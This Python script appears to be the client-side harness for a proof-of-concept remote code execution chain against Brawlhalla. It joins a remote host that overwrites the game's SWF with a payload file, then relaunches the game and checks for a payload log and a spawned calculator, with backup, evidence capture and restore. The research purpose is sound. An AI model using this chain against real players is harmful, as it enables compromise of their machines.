#!/usr/bin/env python3
"""Client side of the chain against a host running elsewhere (the RDP box).

Assumes the host is already up (bh_host.py / "Brawlhalla RDP Host.exe") and
configured to write `--target` to this machine's game SWF.

    python run_remote.py --server XXX --port 23001

Phase 1: launch Brawlhalla with -h/-p, wait for the joined client to replace the
         target SWF with the payload bytes.
Phase 2: relaunch normally, wait for the payload's exec log and calc.
Then: kill everything, restore the target from evidence/backup, print JSON.
"""
import argparse
import hashlib
import json
import os
import subprocess
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
PUB = r'C:\Users\Public'
MARKER = os.path.join(PUB, 'bh_swf_marker.txt')
EXECLOG = os.path.join(PUB, 'bh_swf_exec.txt')
BAT = os.path.join(PUB, 'bh_swf_payload.bat')
DEFAULT_GAME = r'C:\Program Files (x86)\Steam\steamapps\common\Brawlhalla'

STEAM_FALLBACKS = (
    r'C:\Program Files (x86)\Steam\steam.exe',
    r'C:\Program Files\Steam\steam.exe',
)


def find_steam():
    """Locate steam.exe (registry first, then the usual install paths)."""
    try:
        import winreg
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, r'Software\Valve\Steam') as key:
            path, _ = winreg.QueryValueEx(key, 'SteamExe')
        if path and os.path.isfile(path):
            return path
    except OSError:
        pass
    for path in STEAM_FALLBACKS:
        if os.path.isfile(path):
            return path
    return None


def launch_cmd(exe, args, steam, via_steam):
    """Steam launch keeps the SteamAir extension happy; direct is a fallback."""
    if via_steam and steam:
        return [steam, '-applaunch', '291550'] + args
    return [exe] + args


def log(msg):
    print('[%s] %s' % (time.strftime('%H:%M:%S'), msg), flush=True)


def sha256(path):
    h = hashlib.sha256()
    with open(path, 'rb') as fh:
        for chunk in iter(lambda: fh.read(1 << 20), b''):
            h.update(chunk)
    return h.hexdigest()


def kill_all(names):
    for name in names:
        subprocess.run(['taskkill', '/F', '/IM', name],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def find_calc():
    out = subprocess.run(['tasklist', '/FO', 'CSV', '/NH'],
                         capture_output=True, text=True).stdout
    rows = []
    for line in out.splitlines():
        parts = [p.strip().strip('"') for p in line.split('","')]
        if len(parts) < 2:
            continue
        name = parts[0].strip('"')
        if name.lower() in ('calc.exe', 'calculatorapp.exe', 'calculator.exe'):
            rows.append({'Name': name, 'Id': parts[1].strip('"')})
    return rows


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--server', required=True)
    ap.add_argument('--port', type=int, default=23001)
    ap.add_argument('--game', default=DEFAULT_GAME)
    ap.add_argument('--target', default='UI_1.swf')
    ap.add_argument('--payload', default=os.path.join(HERE, 'payload', 'evil.swf'))
    ap.add_argument('--evidence', default=os.path.join(HERE, '..', 'evidence'))
    ap.add_argument('--join-timeout', type=int, default=120)
    ap.add_argument('--exec-timeout', type=int, default=90)
    ap.add_argument('--launch', choices=('steam', 'direct'), default='steam',
                    help='launch through Steam (default) or the exe directly')
    ap.add_argument('--steam', default=None,
                    help='path to steam.exe (auto-detected)')
    a = ap.parse_args()

    steam = a.steam or find_steam()
    via_steam = a.launch == 'steam' and steam is not None
    if a.launch == 'steam' and not steam:
        log('steam.exe not found; falling back to direct launch')

    game = os.path.abspath(a.game)
    exe = os.path.join(game, 'Brawlhalla.exe')
    target = os.path.join(game, a.target)
    payload = os.path.abspath(a.payload)
    ev = os.path.abspath(a.evidence)
    backup_dir = os.path.join(ev, 'backup')
    os.makedirs(backup_dir, exist_ok=True)
    run_dir = os.path.join(ev, 'remote_' + time.strftime('%Y%m%d_%H%M%S'))
    os.makedirs(run_dir, exist_ok=True)
    logpath = os.path.join(run_dir, 'client.log')

    class Tee:
        def write(self, s):
            sys.__stdout__.write(s)
            with open(logpath, 'a', encoding='utf-8') as fh:
                fh.write(s)

        def flush(self):
            sys.__stdout__.flush()

    sys.stdout = Tee()
    result = {'started': time.strftime('%Y-%m-%dT%H:%M:%S'),
              'server': '%s:%d' % (a.server, a.port), 'target': target}
    try:
        for p in (exe, target, payload):
            if not os.path.isfile(p):
                log('missing: %s' % p)
                return 2

        kill_all(['Brawlhalla.exe', 'calc.exe', 'CalculatorApp.exe'])
        time.sleep(1)

        backup = os.path.join(backup_dir, os.path.basename(target) + '.orig')
        original = sha256(target)
        if not os.path.exists(backup) or sha256(backup) != original:
            if not os.path.exists(backup):
                with open(target, 'rb') as src, open(backup, 'wb') as dst:
                    dst.write(src.read())
            original = sha256(backup)
        log('original %s sha256 %s' % (target, original))
        payload_hash = sha256(payload)
        log('payload sha256 %s' % payload_hash)

        env = dict(os.environ, SteamAppId='291550', SteamGameId='291550')

        # phase 1: join the remote host and let it overwrite the SWF
        log('--- phase 1: join %s:%d ---' % (a.server, a.port))
        t0 = time.time()
        g1 = subprocess.Popen(
            launch_cmd(exe, ['-h', a.server, '-p', str(a.port)],
                       steam, via_steam),
            cwd=game, env=env)
        replaced = False
        while time.time() - t0 < a.join_timeout:
            time.sleep(0.5)
            if sha256(target) == payload_hash:
                replaced = True
                break
        result['join'] = {'seconds': round(time.time() - t0, 1), 'replaced': replaced}
        log('join: %s' % json.dumps(result['join']))
        kill_all(['Brawlhalla.exe'])
        try:
            g1.wait(timeout=10)
        except subprocess.TimeoutExpired:
            g1.kill()
        if not replaced:
            log('phase 1 failed: target not replaced')
            return 3

        # phase 2: relaunch, payload runs
        log('--- phase 2: relaunch, payload executes ---')
        for p in (MARKER, EXECLOG, BAT):
            if os.path.exists(p):
                os.remove(p)
        t0 = time.time()
        g2 = subprocess.Popen(
            launch_cmd(exe, ['-forceoffline'], steam, via_steam),
            cwd=game, env=env)
        executed = False
        while time.time() - t0 < a.exec_timeout:
            time.sleep(0.5)
            if os.path.exists(EXECLOG):
                executed = True
                break
        t_exec = round(time.time() - t0, 1)

        calc = []
        t_calc = None
        if executed:
            end = time.time() + 25
            while time.time() < end:
                calc = find_calc()
                if calc:
                    t_calc = round(time.time() - t0, 1)
                    break
                time.sleep(0.4)
            if calc:
                time.sleep(2.5)
                calc = find_calc() or calc

        result['exec'] = {'seconds_to_exec': t_exec, 'seconds_to_calc': t_calc,
                          'marker': os.path.exists(MARKER),
                          'exec_log': os.path.exists(EXECLOG),
                          'calc': calc}
        if os.path.exists(EXECLOG):
            result['exec']['exec_text'] = open(EXECLOG, encoding='utf-8',
                                               errors='replace').read()
        log('exec: %s' % json.dumps(result['exec'], default=str))

        time.sleep(2)
        kill_all(['Brawlhalla.exe', 'calc.exe', 'CalculatorApp.exe'])
        try:
            g2.wait(timeout=10)
        except subprocess.TimeoutExpired:
            g2.kill()

        for p in (MARKER, EXECLOG, BAT):
            if os.path.exists(p):
                with open(p, 'rb') as src:
                    data = src.read()
                with open(os.path.join(run_dir, os.path.basename(p)), 'wb') as dst:
                    dst.write(data)
        return 0 if (executed and calc) else 4
    finally:
        kill_all(['Brawlhalla.exe', 'calc.exe', 'CalculatorApp.exe'])
        backup = os.path.join(backup_dir, os.path.basename(target) + '.orig')
        if os.path.exists(backup):
            with open(backup, 'rb') as src:
                data = src.read()
            with open(target, 'wb') as dst:
                dst.write(data)
            result['restored_sha256'] = sha256(target)
            result['original_sha256'] = sha256(backup)
            result['restored_ok'] = result['restored_sha256'] == result['original_sha256']
            log('restored sha256 %s ok=%s' % (result['restored_sha256'], result['restored_ok']))
        for p in (MARKER, EXECLOG, BAT, os.path.join(PUB, 'bh_swf_error.txt')):
            try:
                os.remove(p)
            except OSError:
                pass
        result['finished'] = time.strftime('%Y-%m-%dT%H:%M:%S')
        with open(os.path.join(run_dir, 'remote_result.json'), 'w', encoding='utf-8') as fh:
            json.dump(result, fh, indent=2, default=str)
        log('result: %s' % json.dumps(result, default=str))
        sys.stdout = sys.__stdout__


if __name__ == '__main__':
    sys.exit(main())
